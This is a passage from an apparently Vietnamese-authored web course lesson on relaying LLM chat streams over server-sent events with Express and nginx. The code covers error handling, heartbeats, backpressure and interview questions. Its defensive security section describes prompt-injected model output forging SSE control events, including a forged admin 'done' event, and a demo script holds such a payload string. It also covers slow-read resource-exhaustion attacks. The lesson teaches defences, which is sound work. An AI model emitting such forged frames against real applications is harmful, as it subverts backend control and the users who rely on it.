<p><strong>What if… you use Express <code>compression</code> globally on your app?</strong> Never disable compression for your entire REST API just to fix one AI endpoint! Instead, configure the middleware filter to skip <code>text/event-stream</code>:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Illustrative snippet (not executed in this lesson — requires the external 'compression' package;</span>
<span class="tok-comment">// equivalent gzip-buffering behavior was measured directly with node:zlib in Demo 2 above)</span>
import compression from 'compression';

app.use(compression({
  filter(req, res) {
    <span class="tok-comment">// Never gzip SSE endpoints — small LLM chunks stall inside the compression buffer</span>
    if (req.path.endsWith('/stream')) return false;
    if (String(res.getHeader('Content-Type') ?? '').includes('text/event-stream')) return false;
    return compression.filter(req, res);
  },
}));</code></pre>

<div class="pitfall co-tieu-de"><p><strong>Trap — Testing your SSE endpoint only with plain <code>curl</code> on <code>localhost</code>.</strong> Plain <code>curl</code> does not send <code>Accept-Encoding: gzip</code> and bypasses nginx/Cloudflare entirely, so your stream looks spotless on your laptop. The moment a real Chrome browser visits your deployed site (always sending <code>Accept-Encoding: gzip, deflate, br</code> through nginx), gzip or <code>proxy_buffering on</code> swallows every chunk until the LLM finishes. Always test with <code>curl -N --compressed</code> against your actual nginx staging URL and watch whether chunks print gradually or dump all at once.</p></div>

<h3>3. Closing the connection at the right moment: pre-header vs mid-stream errors, heartbeats, and zero leaked timers</h3>
<p>Think of an SSE HTTP response like a phone call. If the receptionist tells you the office is closed <em>before</em> transferring your call (invalid input, expired JWT, or the LLM immediately rejects your request with HTTP 429), you hang up immediately with a clean HTTP JSON status code (<code>400</code>, <code>401</code>, <code>429</code>). But once the call is connected and the speaker has already said three words (Express has sent <code>HTTP 200 OK</code> and <code>Content-Type: text/event-stream</code> over the wire), <strong>you cannot rewind time and change the HTTP status code to 500</strong>! Trying to call <code>res.status(500).json(...)</code> after headers are flushed crashes your handler with Node.js error <code>ERR_HTTP_HEADERS_SENT</code>.</p>

<p>At the same time, forgetting to close the stream (<code>res.end()</code>) or forgetting to clear your keep-alive heartbeat timer (<code>clearInterval</code>) leaves zombie sockets and timers piling up in Express and nginx until proxy timeouts kill them — on cuongthai.com, Cloudflare cuts stalled responses around ~100–125 seconds with <strong>HTTP 524</strong> (see <a href="/courses/nginx/learn?lessonSlug=nginx-3-4-timeout">Nginx — Lesson 3.4</a> for how upstream timeouts behave at the proxy layer).</p>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Validate &amp; authorize BEFORE SSE headers</div><div class="lz-nsub">Check auth, input schema, and per-user rate/concurrency limits first. Reject bad requests with ordinary HTTP <code>400</code> / <code>401</code> / <code>429</code> JSON.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Open upstream LLM connection early</div><div class="lz-nsub">Await the initial HTTP response from the LLM SDK before flushing <code>200 text/event-stream</code> so immediate <code>401</code> / <code>429</code> / <code>503</code> errors still map to clean HTTP status codes (and forward <code>Retry-After</code>).</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Commit SSE 200 + start heartbeat timer</div><div class="lz-nsub">Send SSE headers + <code>res.flushHeaders()</code>. Start a periodic SSE comment heartbeat (<code>: ping&#92;n&#92;n</code>, ~15 s in production) so nginx/Cloudflare do not drop connections during long prefill or reasoning pauses.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Forward deltas &amp; track terminal event</div><div class="lz-nsub">Relay every delta immediately. Track <code>sawTerminal</code> (remember Lesson 3.2: an abrupt TCP close ends <code>for await</code> without throwing!).</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Emit done/error &amp; clean up in finally</div><div class="lz-nsub">If <code>sawTerminal</code> is true → emit <code>event: done</code>. If interrupted or threw after <code>res.headersSent</code> → emit sanitized <code>event: error</code>. In <code>finally</code>: always <code>clearInterval(heartbeat)</code>, call <code>res.end()</code> if not already ended, and release concurrency slots.</div></div></div>
</div>

<p><strong>Trade-off to know ("What if the LLM takes 20 seconds just to return headers?"):</strong> Awaiting the upstream response before committing <code>200 text/event-stream</code> gives cleaner HTTP error codes for fast failures (like 401/429). However, if your upstream gateway has slow queuing or a reasoning model takes tens of seconds before returning headers, waiting too long can trigger proxy idle timeouts. In that case, flush SSE <code>200</code> immediately, emit <code>event: status</code> (<code>{"stage":"thinking"}</code>) plus <code>: ping</code> heartbeats, and report any upstream failure through <code>event: error</code> with a structured <code>httpStatus</code> field inside the JSON payload.</p>

<p><strong>Boundary with the next lesson:</strong> Here we make sure the server closes cleanly when a stream finishes or fails upstream. What if the <em>user</em> clicks "Stop generating" or closes the browser tab mid-sentence? Wiring <code>AbortController</code> from React all the way through Express <code>res.on('close')</code> into the LLM provider call so you stop paying for wasted tokens is the full focus of <a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">Lesson 3.4 — Cancelling a stream mid-flight</a>.</p>

<h4>Step-by-step live run 3: Testing all 5 lifecycle &amp; mid-stream failure scenarios with zero leaked timers</h4>
<p>Script <code>03-dong-ket-noi-va-loi-giua-luong.mjs</code> exercises an Express 5 relay across 5 cases: (1) empty input before SSE starts, (2) immediate upstream 429 with <code>Retry-After</code>, (3) slow prefill against a local upstream route that flushes HTTP 200 headers immediately (<code>res.flushHeaders()</code>) and then pauses 260 ms before the first word so Express's <code>: ping</code> heartbeat fires during prefill before finishing with <code>done</code>, (4) upstream silently dropping TCP mid-stream without <code>finish_reason</code>, and (5) upstream sending corrupt JSON mid-stream so the OpenAI SDK throws mid-loop. Read the full Phase 2–5 route body below — pay close attention to where <code>setInterval</code>, <code>res.on('close', stopHeartbeat)</code>, and <code>sawTerminal</code> live:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/llm-3-3-sse-web/03-dong-ket-noi-va-loi-giua-luong.mjs (Phases 2–5: full lifecycle, heartbeat &amp; cleanup)</span>
  try {
    <span class="tok-comment">// Phase 2: Open upstream BEFORE committing 200 SSE so fast 429/401 errors still return JSON HTTP codes</span>
    const client =
      mode === 'mid_drop' || mode === 'mid_error'
        ? oaFlaky
        : mode === 'slow_prefill'
          ? oaSlowPrefill
          : oaNormal;
    const extraHeaders = mode === 'rate_limit' ? { 'x-gia-loi': '429' } : {};
    const upstreamStream = await client.chat.completions.create(
      {
        model: mode === 'mid_error' ? 'FLAKY_MID_ERROR' : 'MODEL_CHAT',
        stream: true,
        stream_options: { include_usage: true },
        messages: [{ role: 'user', content: message }],
      },
      { headers: extraHeaders }
    );

    <span class="tok-comment">// Phase 3: Commit SSE 200 + start periodic heartbeat (80 ms in demo; ~15000 ms in production)</span>
    res.status(200);
    res.setHeader('Content-Type', 'text/event-stream; charset=utf-8');
    res.setHeader('Cache-Control', 'no-cache, no-transform');
    res.setHeader('Connection', 'keep-alive');
    res.setHeader('X-Accel-Buffering', 'no');
    res.flushHeaders();

    activeHeartbeats++;
    heartbeatTimer = setInterval(() =&gt; writeComment(res, 'ping'), 80);
    res.on('close', stopHeartbeat);

    <span class="tok-comment">// Phase 4: Forward every delta and track explicit terminal finish_reason</span>
    let sawTerminal = false;
    let finishReason = null;
    for await (const chunk of upstreamStream) {
      const text = chunk.choices?.[0]?.delta?.content;
      if (text) writeSse(res, 'delta', { text });
      const fr = chunk.choices?.[0]?.finish_reason;
      if (fr) {
        sawTerminal = true;
        finishReason = fr;
      }
    }

    <span class="tok-comment">// Phase 5: Close cleanly — detect silent mid-stream TCP drops via !sawTerminal</span>
    if (!sawTerminal) {
      writeSse(res, 'error', { code: 'UPSTREAM_STREAM_INTERRUPTED', recoverable: true, message: 'Luồng AI bị ngắt trước khi hoàn tất' });
    } else {
      writeSse(res, 'done', { finishReason });
    }
  } catch (err) {
    if (!res.headersSent) {
      if (err?.status === 429) {
        const retryAfter = err.headers?.get?.('retry-after') ?? '1';
        res.setHeader('Retry-After', retryAfter);
        return res.status(429).json({ code: 'UPSTREAM_RATE_LIMIT', retryAfter: Number(retryAfter) });
      }
      return res.status(502).json({ code: 'UPSTREAM_UNAVAILABLE', message: 'Không thể kết nối dịch vụ AI' });
    }
    <span class="tok-comment">// HTTP 200 SSE headers already sent — NEVER call res.status(500); send sanitized event: error</span>
    writeSse(res, 'error', { code: 'STREAM_PROCESSING_FAILED', recoverable: true, message: 'Đã xảy ra lỗi khi đọc luồng AI' });
  } finally {
    stopHeartbeat();
    if (!res.writableEnded) res.end();
    activeStreams--;
  }</code></pre>

<pre><code class="language-bash">node chay/llm-3-3-sse-web/03-dong-ket-noi-va-loi-giua-luong.mjs</code></pre>
<div class="out">[1. Input rong] HTTP 400 JSON | body={"code":"INVALID_INPUT","message":"Câu hỏi tối thiểu 2 ký tự"} | activeStreams=0 activeHeartbeats=0
[2. LLM tra 429 som] HTTP 429 JSON (Retry-After: 1) | body={"code":"UPSTREAM_RATE_LIMIT","retryAfter":1} | activeStreams=0 activeHeartbeats=0
[3. Prefill cham + hoan tat] HTTP 200 SSE | pings=3 (prefill=3) deltas=10 done=1 error=0 | leakedInternal=false | activeStreams=0 activeHeartbeats=0
   -&gt; Khung cuoi: event: done | data: {"finishReason":"stop"}
[4. Upstream cat TCP giua luong] HTTP 200 SSE | pings=0 (prefill=0) deltas=3 done=0 error=1 | leakedInternal=false | activeStreams=0 activeHeartbeats=0
   -&gt; Khung cuoi: event: error | data: {"code":"UPSTREAM_STREAM_INTERRUPTED","recoverable":true,"message":"Luồng AI bị ngắt trước khi hoàn tất"}
Could not parse message into JSON: {BROKEN_JSON_MID_STREAM
From chunk: [ 'data: {BROKEN_JSON_MID_STREAM' ]
[5. Upstream loi JSON giua luong] HTTP 200 SSE | pings=0 (prefill=0) deltas=3 done=0 error=1 | leakedInternal=false | activeStreams=0 activeHeartbeats=0
   -&gt; Khung cuoi: event: error | data: {"code":"STREAM_PROCESSING_FAILED","recoverable":true,"message":"Đã xảy ra lỗi khi đọc luồng AI"}</div>

<p>Notice how cleanly each case behaves: Case 1 returns <code>HTTP 400 JSON</code>; Case 2 returns <code>HTTP 429 JSON</code> with <code>Retry-After: 1</code>; Case 3 emits <code>3</code> heartbeat pings right during the 260 ms prefill pause before the first text delta arrives (<code>prefill=3</code>) then closes cleanly with <code>event: done</code>; Case 4 detects the silent mid-stream TCP drop via <code>!sawTerminal</code> and emits <code>UPSTREAM_STREAM_INTERRUPTED</code>; and Case 5 catches the mid-stream SDK exception without crashing Express or leaking the internal key (<code>leakedInternal=false</code>). Across all five cases, <code>activeStreams=0</code> and <code>activeHeartbeats=0</code>.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — Calling <code>res.status(500).json(...)</code> or letting Express's default error middleware run after SSE headers were flushed.</strong> Once <code>res.flushHeaders()</code> or the first <code>res.write()</code> runs, the HTTP status line is already on the wire. Always check <code>if (!res.headersSent)</code> in your <code>catch</code> block, emit a sanitized <code>event: error</code> frame if headers are already sent, and always clear heartbeat intervals and call <code>res.end()</code> inside <code>finally</code>. Also guard every write with <code>if (res.writableEnded || res.destroyed) return false</code> to avoid <code>ERR_STREAM_WRITE_AFTER_END</code>.</p></div>

<h3>4. Attacker &amp; operations perspective: SSE frame injection, slow-read RAM exhaustion, and four layers of defense</h3>
<p>When you open an SSE streaming endpoint to the public internet, attackers do not just send prompt injections — they also attack the <strong>streaming protocol and server resources</strong> directly. Ask yourself "What if…?" for three real threats:</p>
<ol>
<li><strong>What if the LLM output contains blank lines + fake SSE fields (SSE Frame / Newline Injection)?</strong> Suppose a developer writes <code>res.write('event: delta&#92;ndata: ' + text + '&#92;n&#92;n')</code> directly without <code>JSON.stringify()</code>. Even an ordinary LLM response containing a Markdown code block with blank lines breaks the SSE frame — and worse, a prompt-injected model (or malicious document summarized by the model) can output literal text containing <code>&#92;n&#92;nevent: done&#92;ndata: {"forged":true}&#92;n&#92;n</code>! The browser's SSE parser sees a blank line followed by <code>event: done</code> and treats attacker-controlled model text as a trusted backend control event (related to <strong>OWASP LLM05: Improper Output Handling</strong>). <strong>Fix:</strong> ALWAYS serialize every SSE payload with <code>JSON.stringify(...)</code> (which escapes every newline into <code>&#92;n</code>) and restrict <code>event:</code> names to a fixed allowlist (<code>meta | delta | done | error</code>).</li>
<li><strong>What if an attacker opens SSE streams and stops reading (Slow-Read / Backpressure Exhaustion — OWASP LLM10: Unbounded Consumption)?</strong> Whether it is a malicious script or a real student's phone entering an elevator on dead 3G, if your backend blindly calls <code>res.write()</code> in a loop without checking its boolean return value, Node.js queues megabytes of unsent chunks in RAM per connection — on a 6 GB RAM VPS like cuongthai.com, that causes memory pressure or OS OOM kills (exit 137). <strong>Fix:</strong> When <code>res.write(frame)</code> returns <code>false</code>, pause the upstream loop and wait for <code>'drain'</code> <em>raced against a short <code>drainTimeoutMs</code> and <code>'close'</code></em>. If the client does not drain in time, destroy the slow socket, abort the upstream LLM request, and free the concurrency slot!</li>
<li><strong>What if a user opens 7 tabs on HTTP/1.1, or an upstream error message leaks secrets?</strong> Under HTTP/1.1, browsers allow only 6 concurrent connections per origin; opening 6 SSE chat tabs freezes all other REST API calls on your site until you serve over <strong>HTTP/2</strong> (multiplexing streams over one TCP connection — standard behind Cloudflare + nginx TLS). And never forward raw <code>err.message</code> or stack traces inside <code>event: error</code> (review log hygiene in <a href="/courses/llm-apps/learn?lessonSlug=llm-1-3-xu-ly-loi">Lesson 1.3</a>, and output sanitization which you will cover in <a href="/courses/llm-apps/learn?lessonSlug=llm-7-3-loc-output">Lesson 7.3</a>).</li>
</ol>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Defense 1 · Pre-stream gate</span><span class="lz-v">Require authenticated user + strict CORS origin allowlist + per-user &amp; global concurrency cap (from Lesson 3.1) BEFORE committing SSE headers.</span></div>
<div class="lz-layer"><span class="lz-k">Defense 2 · Safe JSON framing</span><span class="lz-v">Encode every payload via <code>JSON.stringify()</code> and allowlist event names so model text containing <code>&#92;n&#92;n</code> can never inject fake SSE events.</span></div>
<div class="lz-layer"><span class="lz-k">Defense 3 · Backpressure + Drain Timeout</span><span class="lz-v">Respect <code>res.write() === false</code> by awaiting <code>'drain'</code> with a timeout; cut stalled slow-read sockets and abort upstream LLM calls immediately.</span></div>
<div class="lz-layer"><span class="lz-k">Defense 4 · Sanitized Errors + Audit Logs</span><span class="lz-v">Map exceptions to safe app error codes for the browser, log structured metadata (requestId, status, duration, usage) server-side without secrets or raw sensitive prompts.</span></div>
</div>

<h4>Step-by-step live run 4: Proving SSE frame injection and cutting a slow-read attacker cleanly</h4>
<p>Script <code>04-phong-thu-sse-injection-va-slow-client.mjs</code> proves both attacks live: Part 1 injects a forged <code>event: done</code> inside a model delta and compares raw string interpolation against <code>JSON.stringify()</code>; Part 2 streams 7.5 MiB (~7.87 MB on the wire including SSE framing; 120 × 64 KiB chunks) to a normal reader and a stalled slow-read client (<code>res.socket.pause()</code>) with a 180 ms drain timeout. Notice in Part 2 that <code>writeSseWithTimeout()</code> only returns a status string — the caller loop <strong>must</strong> check <code>w === 'SLOW_CLIENT_TIMEOUT' || w === 'CLOSED'</code> and actively call <code>ac.abort(); res.destroy(); break;</code>:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/llm-3-3-sse-web/04-phong-thu-sse-injection-va-slow-client.mjs (Part 1: raw vs JSON.stringify)</span>
const MALICIOUS_LLM_DELTA = 'Phòng B201 trống.&#92;n&#92;nevent: done&#92;ndata: {"forged":true,"role":"admin"}&#92;n&#92;nĐoạn tiếp theo';

const naiveWire = &#96;event: delta&#92;ndata: &#36;{MALICIOUS_LLM_DELTA}&#92;n&#92;nevent: done&#92;ndata: {"forged":false}&#92;n&#92;n&#96;;
const safeWire = &#96;event: delta&#92;ndata: &#36;{JSON.stringify({ text: MALICIOUS_LLM_DELTA })}&#92;n&#92;nevent: done&#92;ndata: &#36;{JSON.stringify({ forged: false })}&#92;n&#92;n&#96;;

const naiveEvents = parseSseFrames(naiveWire); <span class="tok-comment">// 3 events: forged done:admin injected!</span>
const safeEvents = parseSseFrames(safeWire);   <span class="tok-comment">// 2 events: newlines escaped inside JSON</span></code></pre>

<pre><code class="language-javascript"><span class="tok-comment">// chay/llm-3-3-sse-web/04-phong-thu-sse-injection-va-slow-client.mjs (Part 2: backpressure guard + caller abort)</span>
function writeSseWithTimeout(res, frame, drainTimeoutMs) {
  if (res.writableEnded || res.destroyed) return Promise.resolve('CLOSED');
  const ok = res.write(frame);
  if (ok) return Promise.resolve('OK');

  return new Promise((resolve) =&gt; {
    let settled = false;
    const finish = (status) =&gt; {
      if (settled) return;
      settled = true;
      clearTimeout(timer);
      res.off('drain', onDrain);
      res.off('close', onClose);
      resolve(status);
    };
    const onDrain = () =&gt; finish('DRAINED');
    const onClose = () =&gt; finish('CLOSED');
    const timer = setTimeout(() =&gt; finish('SLOW_CLIENT_TIMEOUT'), drainTimeoutMs);
    res.once('drain', onDrain);
    res.once('close', onClose);
  });
}

<span class="tok-comment">// Inside the relay's upstream read loop — MUST inspect status w and abort + destroy on timeout/close</span>
const w = await writeSseWithTimeout(res, &#96;event: delta&#92;ndata: &#36;{JSON.stringify({ text })}&#92;n&#92;n&#96;, drainTimeoutMs);
if (w === 'DRAINED') stat.drainPauses++;
if (w === 'SLOW_CLIENT_TIMEOUT' || w === 'CLOSED') {
  stat.outcome = w;
  stat.upstreamAborted = true;
  ac.abort();      <span class="tok-comment">// Stop upstream LLM token generation immediately</span>
  res.destroy();   <span class="tok-comment">// Drop the stalled client socket to protect VPS RAM</span>
  break outer;
}
stat.chunksWritten++;</code></pre>

<pre><code class="language-bash">node chay/llm-3-3-sse-web/04-phong-thu-sse-injection-va-slow-client.mjs</code></pre>
<div class="out">=== PHAN 1: SSE FRAME INJECTION ===
Naive (data: text tran)  -&gt; so event=3 | danh sach=["delta:Phòng B201 trống.","done:{&#92;"forged&#92;":true,&#92;"role&#92;":&#92;"admin&#92;"}","done:{&#92;"forged&#92;":false}"]
Safe  (JSON.stringify)   -&gt; so event=2 | danh sach=["delta","done"] | giuNguyenXuongDong=true

=== PHAN 2: BACKPRESSURE &amp; SLOW-READ CLIENT ===
Server[normal_reader] -&gt; outcome=COMPLETED | chunksWritten=120/120 | drainPauses=120 | upstreamAborted=false | duration=167ms | activeSlotsAfter=0
Server[slow_attacker] -&gt; outcome=SLOW_CLIENT_TIMEOUT | chunksWritten=21/120 | drainPauses=21 | upstreamAborted=true | duration=213ms | activeSlotsAfter=0
Client[normal_reader] -&gt; receivedBytes=7868310
Client[slow_attacker] -&gt; receivedBytes=65529 (bi ngat de bao ve RAM server)
LLM nhatKy: [{"trangThai":200,"huy":false},{"trangThai":200,"huy":true}]</div>

<p>Read both parts carefully: in Part 1, raw string concatenation allowed model text to forge a brand-new <code>done:{"forged":true,"role":"admin"}</code> event (3 events total instead of 2), whereas <code>JSON.stringify()</code> kept the entire text including blank lines safely inside one <code>delta</code> event (<code>giuNguyenXuongDong=true</code>). In Part 2, the normal client received all 120 chunks (~7.87 MB) cleanly in 167 ms, while the slow-read attacker hit backpressure, was terminated cleanly at chunk 21/120 in 213 ms (<code>SLOW_CLIENT_TIMEOUT</code>), aborted the upstream LLM call (<code>huy:true</code>), and freed its slot (<code>activeSlotsAfter=0</code>).</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — Concatenating raw model text directly into <code>data: &#36;{text}&#92;n&#92;n</code>.</strong> Even without a malicious attacker, almost every useful LLM answer contains newlines (<code>&#92;n</code>) for bullet points or code blocks. Under the WHATWG SSE specification, a newline ends the <code>data:</code> field and two newlines end the entire event frame — silently truncating your UI or letting prompt-injected text forge control events. Wrap every SSE payload in <code>JSON.stringify({ text })</code> without exception.</p></div>

<h3>5. How production teams do this</h3>
<p>When shipping an LLM SSE relay for a real product (like <strong>LabFlow Assistant</strong> in your capstone or the AI features on <strong>cuongthai.com</strong>), engineering teams enforce five operational standards:</p>
<ol>
<li><strong>Dedicated nginx <code>location</code> block for AI streaming:</strong> Never turn off buffering or gzip globally for the whole site (static files and large JSON endpoints still benefit from gzip and buffering). Isolate streaming routes under a clear prefix like <code>/api/ai/</code> with explicit anti-buffering directives and HTTP/1.1 keepalive to upstream.</li>
<li><strong>Task-to-model routing via environment variables:</strong> Keep a single backend SSE endpoint contract (<code>meta</code> / <code>delta</code> / <code>done</code> / <code>error</code>) while reading model names and provider base URLs from <code>process.env</code> so you can swap models or fail over gateways without touching React.</li>
<li><strong>Per-user daily cost/token caps &amp; real usage logging:</strong> Always log real <code>usage</code> from the terminal stream chunk (remember <code>stream_options: { include_usage: true }</code> for OpenAI, and combining <code>message_start</code> + <code>message_delta</code> for Anthropic) — never rely solely on estimated counts for billing alerts.</li>
<li><strong>Serve over HTTP/2 at the edge (Cloudflare / nginx TLS):</strong> Eliminates HTTP/1.1's 6-connection-per-domain browser cap when users keep multiple AI tabs open.</li>
<li><strong>Full-stack continuity across stacks:</strong> In <a href="/courses/llm-apps/learn?lessonSlug=llm-8-1-backend-node">Lesson 8.1</a> and <a href="/courses/llm-apps/learn?lessonSlug=llm-8-2-frontend-stream">Lesson 8.2</a>, you will wire this exact Express SSE relay to PostgreSQL conversation storage and a live React chat UI; in <a href="/courses/llm-apps/learn?lessonSlug=llm-9-1-backend-fastapi">Lesson 9.1</a> (and later in depth in <a href="/courses/fastapi">the FastAPI course</a>), you will build the same relay in Python using FastAPI's <code>StreamingResponse</code>; and in <a href="/courses/llm-apps/learn?lessonSlug=llm-10-2-xay-dung">Lesson 10.2</a>, you will stream status + tool calling events together.</li>
</ol>

<p><strong>Production nginx configuration for an LLM SSE prefix</strong> <em>(illustrative snippet — not executed in this lesson because nginx is not run inside the demo runner; equivalent proxy buffering vs <code>X-Accel-Buffering: no</code> behavior was measured live in Demo 2 above)</em>:</p>

<pre><code class="language-text"># /etc/nginx/conf.d/labflow.conf — dedicated streaming location on VPS
location /api/ai/ {
    proxy_pass http://express_backend:4000;
    proxy_http_version 1.1;
    proxy_set_header Connection "";
    proxy_set_header Host $host;
    proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;

    # Disable nginx buffering, caching, and gzip ONLY on AI streaming routes
    proxy_buffering off;
    proxy_cache off;
    gzip off;
    chunked_transfer_encoding on;

    # Allow long streaming turns while Express sends ': ping' heartbeats every 15s
    proxy_read_timeout 300s;
    proxy_send_timeout 300s;
}</code></pre>

<p><strong>Connecting the same Express relay to a real LLM provider on your own machine</strong> <em>(illustrative snippet — not executed here because no live API key is used during lesson authoring; identical protocol ran in Demos 1–4 against <code>cong-cu/llm-gia.mjs</code>)</em>:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Read secrets and model routing from environment variables — NEVER hardcode API keys</span>
import OpenAI from 'openai';

const llmClient = new OpenAI({
  apiKey: process.env.LLM_API_KEY,
  baseURL: process.env.LLM_BASE_URL, <span class="tok-comment">// optional: OpenAI-compatible gateway URL</span>
});

const MODEL_CHAT = process.env.LLM_MODEL_CHAT || 'MODEL_TOT';</code></pre>

<h3>6. What interviewers will ask</h3>
<ol>
<li><strong>[Intern / Fresher] "Why do production AI chat apps usually stream over <code>POST</code> + <code>fetch</code> + <code>ReadableStream</code> instead of the browser's built-in <code>new EventSource()</code>?"</strong>
<br><em>Sample answer:</em> <code>EventSource</code> only supports <code>GET</code> (putting long prompts and history in query strings hits URL limits and leaks user prompts into proxy access logs), cannot attach custom <code>Authorization</code> headers natively, hides JSON error bodies on <code>400/401/429</code>, and automatically reconnects when a finite LLM stream ends — risking double-billing unless explicitly closed. <code>fetch(POST)</code> solves all four while keeping the exact same lightweight <code>text/event-stream</code> SSE wire format.
<br><em>Follow-up "why" question:</em> "Then when <em>would</em> you still choose <code>GET</code> + <code>EventSource</code>?" (Answer: infinite one-way notification/telemetry feeds where automatic reconnection + <code>Last-Event-ID</code> replay is desirable, using short-lived tickets or HttpOnly cookies for auth.)
<br><em>Common mistake:</em> Saying "SSE only works with <code>EventSource</code>" or "you need WebSockets just to send a POST body and stream AI tokens back."</li>

<li><strong>[Fresher / 1 year] "Your LLM chat streams smoothly word-by-word on <code>localhost</code>, but after deploying behind Express + nginx + Cloudflare, users stare at a blank screen for 8 seconds and then the entire answer appears at once. How do you debug it step by step?"</strong>
<br><em>Sample answer:</em> Check each buffering layer from inside out: (1) Express code — ensure no accumulation before <code>res.write</code> and call <code>res.flushHeaders()</code>; (2) Compression middleware — test with <code>curl -N --compressed</code> and verify gzip/brotli skips <code>text/event-stream</code> plus <code>Cache-Control: no-cache, no-transform</code>; (3) nginx — verify <code>X-Accel-Buffering: no</code> and <code>proxy_buffering off; gzip off;</code> on the streaming location; (4) Upstream gateway — measure TTFT vs spread to rule out a "fake stream" gateway dumping all chunks at once.
<br><em>Follow-up "why" question:</em> "Why did plain <code>curl</code> work fine while Chrome froze?" (Answer: Chrome sends <code>Accept-Encoding: gzip, deflate, br</code> automatically, triggering the compression buffer, whereas plain <code>curl</code> does not unless given <code>--compressed</code>.)
<br><em>Common mistake:</em> Blaming React rendering performance or immediately rewriting the feature in WebSockets without checking compression and nginx buffering.</li>

<li><strong>[1–2 years] "After Express sends <code>HTTP 200 OK</code> and streams 40% of an AI reply, the upstream LLM provider drops the connection or throws an error. What happens on the server and client?"</strong>
<br><em>Sample answer:</em> Once headers are sent (<code>res.headersSent === true</code>), the server cannot change the HTTP status code to <code>500</code> — calling <code>res.status(500)</code> throws <code>ERR_HTTP_HEADERS_SENT</code>. Instead, track a <code>sawTerminal</code> flag (since a clean TCP close ends <code>for await</code> without throwing), emit a sanitized app-level <code>event: error</code> JSON frame (no stack trace or API key), and in <code>finally</code> clear the heartbeat timer, call <code>res.end()</code>, and release concurrency slots. The frontend renders a recoverable retry state instead of marking a half-finished message complete.
<br><em>Follow-up "why" question:</em> "What about errors that happen <em>before</em> streaming starts, like an upstream 429?" (Answer: Validate input/auth and await the initial upstream stream response before flushing SSE <code>200</code> when latency permits, so early <code>400/401/429</code> failures still return proper HTTP status codes and <code>Retry-After</code>.)
<br><em>Common mistake:</em> Returning <code>res.status(500)</code> inside <code>catch</code> without checking <code>res.headersSent</code>, or forgetting to clear the <code>setInterval</code> heartbeat timer.</li>

<li><strong>[3+ years / Senior] "Hundreds of users stream LLM replies concurrently on a memory-constrained VPS, and some are on stalling mobile networks or deliberately slow-reading sockets. How do you protect Node.js memory and upstream spend?"</strong>
<br><em>Sample answer:</em> Combine four controls: (1) Enforce pre-stream admission control (per-user and global active-stream caps, backed by Redis across multiple instances); (2) Respect Node stream backpressure — when <code>res.write()</code> returns <code>false</code>, pause consuming upstream chunks and race <code>'drain'</code> against a strict <code>drainTimeoutMs</code> and <code>'close'</code>; on timeout, destroy the stalled client socket and call <code>abortController.abort()</code> on the upstream LLM call immediately to halt token billing; (3) Enforce a hard max stream duration and <code>maxChars</code> cap; (4) Serve over HTTP/2 so legitimate multi-tab users are not blocked by HTTP/1.1's 6-connection limit.
<br><em>Follow-up "why" question:</em> "Why isn't awaiting <code>'drain'</code> alone enough without a timeout?" (Answer: A stalled attacker never drains the TCP receive window, so awaiting <code>'drain'</code> forever pins the upstream LLM socket, concurrency slot, and memory indefinitely.)
<br><em>Common mistake:</em> Ignoring the boolean return value of <code>res.write()</code> or thinking TCP automatically slows down an <code>async</code> loop that keeps writing without checking backpressure.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
<ol>
<li>Run all four demo scripts locally on Node 22+: <code>node chay/llm-3-3-sse-web/01-relay-sse-express-chuan-hoa.mjs</code> through <code>04-phong-thu-sse-injection-va-slow-client.mjs</code> and observe the real timings and outputs.</li>
<li>Open <code>chay/llm-3-3-sse-web/02-do-buffer-va-gzip-va-proxy.mjs</code>. In route <code>/bad/gzip-no-flush</code>, add <code>gzip.flush(zlib.constants.Z_SYNC_FLUSH)</code> right after each <code>gzip.write(...)</code> and re-run the script. Compare Case B's <code>first</code>, <code>spread</code>, and <code>Verdict</code> before and after.</li>
<li>Open <code>chay/llm-3-3-sse-web/03-dong-ket-noi-va-loi-giua-luong.mjs</code>. Add a 6th test case with <code>mode: 'auth_fail'</code>: extend <code>extraHeaders</code> in Phase 2 to send <code>{ 'x-gia-loi': '401' }</code> when <code>mode === 'auth_fail'</code> (since only <code>mid_drop</code>, <code>mid_error</code>, and <code>slow_prefill</code> route to the local test server, <code>auth_fail</code> automatically goes to <code>oaNormal</code>, the mock LLM). Verify your Express handler maps it to <code>HTTP 502</code> (or <code>503</code>) JSON <em>without</em> leaking <code>401</code> or internal API key details to the end user, while keeping <code>activeStreams=0</code> and <code>activeHeartbeats=0</code>.</li>
<li>Open <code>chay/llm-3-3-sse-web/04-phong-thu-sse-injection-va-slow-client.mjs</code>. Lower <code>drainTimeoutMs</code> from <code>180</code> to <code>60</code> on the slow client URL and re-run. Observe that <code>slow_attacker</code>'s <code>duration</code> drops by ~120 ms (from ~213 ms down to ~93 ms) and aborts the upstream LLM sooner — while <code>chunksWritten</code> stays around ~21/120 because those first 21 × 64 KiB chunks (~1.37 MB, written at <code>treMs: 0</code> in ~33 ms) fill the OS kernel TCP buffer before backpressure stalls on the next chunk (so <code>chunksWritten</code> is determined by TCP buffer capacity, not <code>drainTimeoutMs</code>).</li>
</ol>
